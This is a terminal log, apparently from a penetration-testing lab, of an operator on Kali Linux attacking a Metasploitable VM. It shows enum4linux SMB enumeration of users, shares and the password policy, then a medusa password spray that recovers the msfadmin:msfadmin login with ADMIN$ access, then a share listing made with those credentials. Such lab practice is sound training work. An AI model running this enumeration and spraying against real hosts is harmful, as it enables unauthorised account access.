──(root㉿kali)-[/home/anderson]
└─# enum4linux -a 192.168.56.101 | tee enum4_output.txt               
Starting enum4linux v0.9.1 ( http://labs.portcullis.co.uk/application/enum4linux/ ) on Tue Dec 15 14:08:10 2026

 =========================================( Target Information )=========================================

Target ........... 192.168.56.101
RID Range ........ 500-550,1000-1050
Username ......... ''
Password ......... ''
Known Usernames .. administrator, guest, krbtgt, domain admins, root, bin, none


 ===========================( Enumerating Workgroup/Domain on 192.168.56.101 )===========================


[+] Got domain/workgroup name: WORKGROUP


 ===============================( Nbtstat Information for 192.168.56.101 )===============================

Looking up status of 192.168.56.101
        METASPLOITABLE  <00> -         B <ACTIVE>  Workstation Service
        METASPLOITABLE  <03> -         B <ACTIVE>  Messenger Service
        METASPLOITABLE  <20> -         B <ACTIVE>  File Server Service
        ..__MSBROWSE__. <01> - <GROUP> B <ACTIVE>  Master Browser
        WORKGROUP       <00> - <GROUP> B <ACTIVE>  Domain/Workgroup Name
        WORKGROUP       <1d> -         B <ACTIVE>  Master Browser
        WORKGROUP       <1e> - <GROUP> B <ACTIVE>  Browser Service Elections

        MAC Address = 00-00-00-00-00-00

 ==================================( Session Check on 192.168.56.101 )==================================


[+] Server 192.168.56.101 allows sessions using username '', password ''


 ===============================( Getting domain SID for 192.168.56.101 )===============================

Domain Name: WORKGROUP
Domain Sid: (NULL SID)

[+] Can't determine if host is part of domain or part of a workgroup


 ==================================( OS information on 192.168.56.101 )==================================


[E] Can't get OS info with smbclient


[+] Got OS info for 192.168.56.101 from srvinfo: 
        METASPLOITABLE Wk Sv PrQ Unx NT SNT metasploitable server (Samba 3.0.20-Debian)                                                                                                                                                     
        platform_id     :       500
        os version      :       4.9
        server type     :       0x9a03


 ======================================( Users on 192.168.56.101 )======================================
                                                                                                                                                                                                                                            
index: 0x1 RID: 0x3f2 acb: 0x00000011 Account: games    Name: games     Desc: (null)                                                                                                                                                        
index: 0x2 RID: 0x1f5 acb: 0x00000011 Account: nobody   Name: nobody    Desc: (null)
index: 0x3 RID: 0x4ba acb: 0x00000011 Account: bind     Name: (null)    Desc: (null)
index: 0x4 RID: 0x402 acb: 0x00000011 Account: proxy    Name: proxy     Desc: (null)
index: 0x5 RID: 0x4b4 acb: 0x00000011 Account: syslog   Name: (null)    Desc: (null)
index: 0x6 RID: 0xbba acb: 0x00000010 Account: user     Name: just a user,111,, Desc: (null)
index: 0x7 RID: 0x42a acb: 0x00000011 Account: www-data Name: www-data  Desc: (null)
index: 0x8 RID: 0x3e8 acb: 0x00000011 Account: root     Name: root      Desc: (null)
index: 0x9 RID: 0x3fa acb: 0x00000011 Account: news     Name: news      Desc: (null)
index: 0xa RID: 0x4c0 acb: 0x00000011 Account: postgres Name: PostgreSQL administrator,,,       Desc: (null)
index: 0xb RID: 0x3ec acb: 0x00000011 Account: bin      Name: bin       Desc: (null)
index: 0xc RID: 0x3f8 acb: 0x00000011 Account: mail     Name: mail      Desc: (null)
index: 0xd RID: 0x4c6 acb: 0x00000011 Account: distccd  Name: (null)    Desc: (null)
index: 0xe RID: 0x4ca acb: 0x00000011 Account: proftpd  Name: (null)    Desc: (null)
index: 0xf RID: 0x4b2 acb: 0x00000011 Account: dhcp     Name: (null)    Desc: (null)
index: 0x10 RID: 0x3ea acb: 0x00000011 Account: daemon  Name: daemon    Desc: (null)
index: 0x11 RID: 0x4b8 acb: 0x00000011 Account: sshd    Name: (null)    Desc: (null)
index: 0x12 RID: 0x3f4 acb: 0x00000011 Account: man     Name: man       Desc: (null)
index: 0x13 RID: 0x3f6 acb: 0x00000011 Account: lp      Name: lp        Desc: (null)
index: 0x14 RID: 0x4c2 acb: 0x00000011 Account: mysql   Name: MySQL Server,,,   Desc: (null)
index: 0x15 RID: 0x43a acb: 0x00000011 Account: gnats   Name: Gnats Bug-Reporting System (admin)        Desc: (null)
index: 0x16 RID: 0x4b0 acb: 0x00000011 Account: libuuid Name: (null)    Desc: (null)
index: 0x17 RID: 0x42c acb: 0x00000011 Account: backup  Name: backup    Desc: (null)
index: 0x18 RID: 0xbb8 acb: 0x00000010 Account: msfadmin        Name: msfadmin,,,       Desc: (null)
index: 0x19 RID: 0x4c8 acb: 0x00000011 Account: telnetd Name: (null)    Desc: (null)
index: 0x1a RID: 0x3ee acb: 0x00000011 Account: sys     Name: sys       Desc: (null)
index: 0x1b RID: 0x4b6 acb: 0x00000011 Account: klog    Name: (null)    Desc: (null)
index: 0x1c RID: 0x4bc acb: 0x00000011 Account: postfix Name: (null)    Desc: (null)
index: 0x1d RID: 0xbbc acb: 0x00000011 Account: service Name: ,,,       Desc: (null)
index: 0x1e RID: 0x434 acb: 0x00000011 Account: list    Name: Mailing List Manager      Desc: (null)
index: 0x1f RID: 0x436 acb: 0x00000011 Account: irc     Name: ircd      Desc: (null)
index: 0x20 RID: 0x4be acb: 0x00000011 Account: ftp     Name: (null)    Desc: (null)
index: 0x21 RID: 0x4c4 acb: 0x00000011 Account: tomcat55        Name: (null)    Desc: (null)
index: 0x22 RID: 0x3f0 acb: 0x00000011 Account: sync    Name: sync      Desc: (null)
index: 0x23 RID: 0x3fc acb: 0x00000011 Account: uucp    Name: uucp      Desc: (null)

user:[games] rid:[0x3f2]
user:[nobody] rid:[0x1f5]
user:[bind] rid:[0x4ba]
user:[proxy] rid:[0x402]
user:[syslog] rid:[0x4b4]
user:[user] rid:[0xbba]
user:[www-data] rid:[0x42a]
user:[root] rid:[0x3e8]
user:[news] rid:[0x3fa]
user:[postgres] rid:[0x4c0]
user:[bin] rid:[0x3ec]
user:[mail] rid:[0x3f8]
user:[distccd] rid:[0x4c6]
user:[proftpd] rid:[0x4ca]
user:[dhcp] rid:[0x4b2]
user:[daemon] rid:[0x3ea]
user:[sshd] rid:[0x4b8]
user:[man] rid:[0x3f4]
user:[lp] rid:[0x3f6]
user:[mysql] rid:[0x4c2]
user:[gnats] rid:[0x43a]
user:[libuuid] rid:[0x4b0]
user:[backup] rid:[0x42c]
user:[msfadmin] rid:[0xbb8]
user:[telnetd] rid:[0x4c8]
user:[sys] rid:[0x3ee]
user:[klog] rid:[0x4b6]
user:[postfix] rid:[0x4bc]
user:[service] rid:[0xbbc]
user:[list] rid:[0x434]
user:[irc] rid:[0x436]
user:[ftp] rid:[0x4be]
user:[tomcat55] rid:[0x4c4]
user:[sync] rid:[0x3f0]
user:[uucp] rid:[0x3fc]

 ================================( Share Enumeration on 192.168.56.101 )================================
                                                                                                                                                                                                                                            
                                                                                                                                                                                                                                            
        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk      
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
Reconnecting with SMB1 for workgroup listing.

        Server               Comment
        ---------            -------

        Workgroup            Master
        ---------            -------
        WORKGROUP            METASPLOITABLE

[+] Attempting to map shares on 192.168.56.101                                                                                                                                                                                              
                                                                                                                                                                                                                                            
//192.168.56.101/print$ Mapping: DENIED Listing: N/A Writing: N/A                                                                                                                                                                           
//192.168.56.101/tmp    Mapping: OK Listing: OK Writing: N/A
//192.168.56.101/opt    Mapping: DENIED Listing: N/A Writing: N/A

[E] Can't understand response:                                                                                                                                                                                                              
                                                                                                                                                                                                                                            
NT_STATUS_NETWORK_ACCESS_DENIED listing \*                                                                                                                                                                                                  
//192.168.56.101/IPC$   Mapping: N/A Listing: N/A Writing: N/A
//192.168.56.101/ADMIN$ Mapping: DENIED Listing: N/A Writing: N/A

 ===========================( Password Policy Information for 192.168.56.101 )===========================
                                                                                                                                                                                                                                            
Password:                                                                                                                                                                                                                                   


[+] Attaching to 192.168.56.101 using a NULL share

[+] Trying protocol 139/SMB...

[+] Found domain(s):

        [+] METASPLOITABLE
        [+] Builtin

[+] Password Info for Domain: METASPLOITABLE

        [+] Minimum password length: 5
        [+] Password history length: None
        [+] Maximum password age: Not Set
        [+] Password Complexity Flags: 000000

                [+] Domain Refuse Password Change: 0
                [+] Domain Password Store Cleartext: 0
                [+] Domain Password Lockout Admins: 0
                [+] Domain Password No Clear Change: 0
                [+] Domain Password No Anon Change: 0
                [+] Domain Password Complex: 0

        [+] Minimum password age: None
        [+] Reset Account Lockout Counter: 30 minutes 
        [+] Locked Account Duration: 30 minutes 
        [+] Account Lockout Threshold: None
        [+] Forced Log off Time: Not Set



[+] Retieved partial password policy with rpcclient:                                                                                                                                                                                        
                                                                                                                                                                                                                                            
                                                                                                                                                                                                                                            
Password Complexity: Disabled                                                                                                                                                                                                               
Minimum Password Length: 0


 ======================================( Groups on 192.168.56.101 )======================================
                                                                                                                                                                                                                                            
                                                                                                                                                                                                                                            
[+] Getting builtin groups:                                                                                                                                                                                                                 
                                                                                                                                                                                                                                            
                                                                                                                                                                                                                                            
[+]  Getting builtin group memberships:                                                                                                                                                                                                     
                                                                                                                                                                                                                                            
                                                                                                                                                                                                                                            
[+]  Getting local groups:                                                                                                                                                                                                                  
                                                                                                                                                                                                                                            
                                                                                                                                                                                                                                            
[+]  Getting local group memberships:                                                                                                                                                                                                       
                                                                                                                                                                                                                                            
                                                                                                                                                                                                                                            
[+]  Getting domain groups:                                                                                                                                                                                                                 
                                                                                                                                                                                                                                            
                                                                                                                                                                                                                                            
[+]  Getting domain group memberships:                                                                                                                                                                                                      
                                                                                                                                                                                                                                            
                                                                                                                                                                                                                                            
 =================( Users on 192.168.56.101 via RID cycling (RIDS: 500-550,1000-1050) )=================
                                                                                                                                                                                                                                            
                                                                                                                                                                                                                                            
[I] Found new SID:                                                                                                                                                                                                                          
S-1-5-21-1042354039-2475377354-766472396                                                                                                                                                                                                    

[+] Enumerating users using SID S-1-5-21-1042354039-2475377354-766472396 and logon username '', password ''                                                                                                                                 
                                                                                                                                                                                                                                            
S-1-5-21-1042354039-2475377354-766472396-500 METASPLOITABLE\Administrator (Local User)                                                                                                                                                      
S-1-5-21-1042354039-2475377354-766472396-501 METASPLOITABLE\nobody (Local User)
S-1-5-21-1042354039-2475377354-766472396-512 METASPLOITABLE\Domain Admins (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-513 METASPLOITABLE\Domain Users (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-514 METASPLOITABLE\Domain Guests (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1000 METASPLOITABLE\root (Local User)
S-1-5-21-1042354039-2475377354-766472396-1001 METASPLOITABLE\root (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1002 METASPLOITABLE\daemon (Local User)
S-1-5-21-1042354039-2475377354-766472396-1003 METASPLOITABLE\daemon (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1004 METASPLOITABLE\bin (Local User)
S-1-5-21-1042354039-2475377354-766472396-1005 METASPLOITABLE\bin (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1006 METASPLOITABLE\sys (Local User)
S-1-5-21-1042354039-2475377354-766472396-1007 METASPLOITABLE\sys (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1008 METASPLOITABLE\sync (Local User)
S-1-5-21-1042354039-2475377354-766472396-1009 METASPLOITABLE\adm (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1010 METASPLOITABLE\games (Local User)
S-1-5-21-1042354039-2475377354-766472396-1011 METASPLOITABLE\tty (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1012 METASPLOITABLE\man (Local User)
S-1-5-21-1042354039-2475377354-766472396-1013 METASPLOITABLE\disk (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1014 METASPLOITABLE\lp (Local User)
S-1-5-21-1042354039-2475377354-766472396-1015 METASPLOITABLE\lp (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1016 METASPLOITABLE\mail (Local User)
S-1-5-21-1042354039-2475377354-766472396-1017 METASPLOITABLE\mail (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1018 METASPLOITABLE\news (Local User)
S-1-5-21-1042354039-2475377354-766472396-1019 METASPLOITABLE\news (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1020 METASPLOITABLE\uucp (Local User)
S-1-5-21-1042354039-2475377354-766472396-1021 METASPLOITABLE\uucp (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1025 METASPLOITABLE\man (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1026 METASPLOITABLE\proxy (Local User)
S-1-5-21-1042354039-2475377354-766472396-1027 METASPLOITABLE\proxy (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1031 METASPLOITABLE\kmem (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1041 METASPLOITABLE\dialout (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1043 METASPLOITABLE\fax (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1045 METASPLOITABLE\voice (Domain Group)
S-1-5-21-1042354039-2475377354-766472396-1049 METASPLOITABLE\cdrom (Domain Group)

 ==============================( Getting printer info for 192.168.56.101 )==============================
                                                                                                                                                                                                                                            
No printers returned.                                                                                                                                                                                                                       


enum4linux complete on Tue Dec 15 14:08:23 2026

                                                                                                                                                                                                                                            
┌──(root㉿kali)-[/home/anderson]
└─# 
                                                                                                                                                                                                                                            
┌──(root㉿kali)-[/home/anderson]
└─# echo -e "user\nmsfadmin\nservice" > smb_user.txt                  
                                                                                                                                                                                                                                            
┌──(root㉿kali)-[/home/anderson]
└─# echo -e "user\nmsfadmin\nservice" > smb_users.txt                                      
                                                                                                                                                                                                                                            
┌──(root㉿kali)-[/home/anderson]
└─# rm smb_user.txt                                    
                                                                                                                                                                                                                                            
┌──(root㉿kali)-[/home/anderson]
└─# ls -la
total 240
drwx------ 19 anderson anderson  4096 Dec 15 14:12 .
drwxr-xr-x  4 root     root      4096 Dec 14 09:42 ..
-rw-r--r--  1 root     root       248 Dec 14 11:15 192.168.56.101
-rw-------  1 anderson anderson   525 Dec 15 14:07 .bash_history
-rw-r--r--  1 anderson anderson   220 Aug 12 04:50 .bash_logout
-rw-r--r--  1 anderson anderson  5578 Oct  9 13:34 .bashrc
-rw-r--r--  1 anderson anderson  3526 Aug 12 04:50 .bashrc.original
drwxrwxr-x 10 anderson anderson  4096 Dec 14 15:23 .cache
-rw-r--r--  1 root     root      1312 Dec 15 14:05 comandos_kali.txt
-rw-r--r--  1 root     root       853 Dec 15 13:51 comandos_limpos.sh
drwxr-xr-x 14 anderson anderson  4096 Dec 14 14:43 .config
drwxr-xr-x  2 anderson anderson  4096 Dec 14 10:16 Desktop
-rw-r--r--  1 anderson anderson    35 Dec 14 10:16 .dmrc
drwxr-xr-x  2 anderson anderson  4096 Dec 14 10:16 Documents
drwxr-xr-x  2 anderson anderson  4096 Dec 14 10:16 Downloads
-rw-rw-r--  1 anderson anderson 12227 Dec 15 14:08 enum4_output.txt
-rw-r--r--  1 anderson anderson 11759 Aug 26 09:26 .face
lrwxrwxrwx  1 anderson anderson     5 Aug 26 09:26 .face.icon -> .face
drwx------  3 anderson anderson  4096 Dec 14 10:16 .gnupg
-rw-------  1 anderson anderson     0 Dec 14 10:16 .ICEauthority
drwxr-xr-x  3 anderson anderson  4096 Oct  9 13:34 .java
drwx------  2 anderson anderson  4096 Dec 14 13:16 .john
drwxr-xr-x  5 anderson anderson  4096 Dec 14 10:16 .local
drwxrwxr-x  5 anderson anderson  4096 Dec 14 14:58 .mozilla
drwxr-xr-x  2 anderson anderson  4096 Dec 14 10:16 Music
-rw-rw-r--  1 anderson anderson    32 Dec 14 14:42 pass.txt
drwxr-xr-x  2 anderson anderson  4096 Dec 14 10:16 Pictures
-rw-r--r--  1 anderson anderson   807 Aug 12 04:50 .profile
drwxr-xr-x  2 anderson anderson  4096 Dec 14 10:16 Projects
drwxr-xr-x  2 anderson anderson  4096 Dec 14 10:16 Public
-rw-r--r--  1 root     root        36 Dec 15 13:21 senhas_pray.txt
-rw-r--r--  1 root     root        43 Dec 15 13:29 senhas_spray.txt
-rw-r--r--  1 root     root        22 Dec 15 14:12 smb_users.txt
drwx------  3 anderson anderson  4096 Dec 14 10:16 .ssh
-rw-r--r--  1 anderson anderson     0 Dec 14 09:48 .sudo_as_admin_successful
drwxr-xr-x  2 anderson anderson  4096 Dec 14 10:16 Templates
-rw-r--r--  1 root     root        32 Dec 15 14:07 todos_comandos.txt
-rw-rw-r--  1 anderson anderson    25 Dec 14 14:41 users.txt
-rw-rw-r--  1 anderson anderson  4812 Dec 14 10:36 varredura.txt
-rw-r-----  1 anderson anderson     5 Dec 14 10:16 .vboxclient-clipboard-tty7-control.pid
-rw-r-----  1 anderson anderson     5 Dec 14 10:16 .vboxclient-clipboard-tty7-service.pid
-rw-r-----  1 anderson anderson     5 Dec 14 10:16 .vboxclient-draganddrop-tty7-control.pid
-rw-r-----  1 anderson anderson     5 Dec 14 10:16 .vboxclient-draganddrop-tty7-service.pid
-rw-r-----  1 anderson anderson     5 Dec 14 10:16 .vboxclient-hostversion-tty7-control.pid
-rw-r-----  1 anderson anderson     5 Dec 14 10:16 .vboxclient-seamless-tty7-control.pid
-rw-r-----  1 anderson anderson     5 Dec 14 10:16 .vboxclient-seamless-tty7-service.pid
-rw-r-----  1 anderson anderson     5 Dec 14 10:16 .vboxclient-vmsvga-session-tty7-control.pid
-rw-r-----  1 anderson anderson     5 Dec 14 10:16 .vboxclient-vmsvga-session-tty7-service.pid
drwxr-xr-x  2 anderson anderson  4096 Dec 14 10:16 Videos
-rw-------  1 anderson anderson    49 Dec 14 10:16 .Xauthority
-rw-------  1 anderson anderson 10131 Dec 15 13:50 .xsession-errors
-rw-r--r--  1 anderson anderson   336 Aug 14 10:14 .zprofile
-rw-r--r--  1 anderson anderson 10882 Aug 14 10:14 .zshrc
                                                                                                                                                                                                                                            
┌──(root㉿kali)-[/home/anderson]
└─# echo -e "password\n123456\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt            
                                                                                                                                                                                                                                            
┌──(root㉿kali)-[/home/anderson]
└─# medusa -h 192.168.56.101 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50      
Medusa v2.3 [http://www.foofus.net] (C) JoMo-Kun / Foofus Networks <jmk@foofus.net>

2026-12-15 14:13:07 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 3, 0 complete) Password: password (1 of 5 complete)
2026-12-15 14:13:07 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 3, 0 complete) Password: 123456 (2 of 5 complete)
2026-12-15 14:13:07 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 3, 0 complete) Password: 123456 (3 of 5 complete)
2026-12-15 14:13:07 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 3, 0 complete) Password: Welcome123 (4 of 5 complete)
2026-12-15 14:13:07 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: user (1 of 3, 1 complete) Password: msfadmin (5 of 5 complete)
2026-12-15 14:13:07 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 3, 1 complete) Password: password (1 of 5 complete)
2026-12-15 14:13:07 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 3, 1 complete) Password: 123456 (2 of 5 complete)
2026-12-15 14:13:07 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 3, 1 complete) Password: 123456 (3 of 5 complete)
2026-12-15 14:13:07 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 3, 1 complete) Password: Welcome123 (4 of 5 complete)
2026-12-15 14:13:07 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: msfadmin (2 of 3, 2 complete) Password: msfadmin (5 of 5 complete)
2026-12-15 14:13:07 ACCOUNT FOUND: [smbnt] Host: 192.168.56.101 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
2026-12-15 14:13:07 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: service (3 of 3, 3 complete) Password: password (1 of 5 complete)
2026-12-15 14:13:07 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: service (3 of 3, 3 complete) Password: 123456 (2 of 5 complete)
2026-12-15 14:13:07 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: service (3 of 3, 3 complete) Password: 123456 (3 of 5 complete)
2026-12-15 14:13:07 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: service (3 of 3, 3 complete) Password: Welcome123 (4 of 5 complete)
2026-12-15 14:13:07 ACCOUNT CHECK: [smbnt] Host: 192.168.56.101 (1 of 1, 0 complete) User: service (3 of 3, 4 complete) Password: msfadmin (5 of 5 complete)
                                                                                                                                                                                                                                            
┌──(root㉿kali)-[/home/anderson]
└─# smbclient -L //192.168.56.101 -U msfadmin                                              
Password for [WORKGROUP\msfadmin]:

        Sharename       Type      Comment
        ---------       ----      -------
        print$          Disk      Printer Drivers
        tmp             Disk      oh noes!
        opt             Disk      
        IPC$            IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        ADMIN$          IPC       IPC Service (metasploitable server (Samba 3.0.20-Debian))
        msfadmin        Disk      Home Directories
Reconnecting with SMB1 for workgroup listing.

        Server               Comment
        ---------            -------

        Workgroup            Master
        ---------            -------
        WORKGROUP            METASPLOITABLE
                                                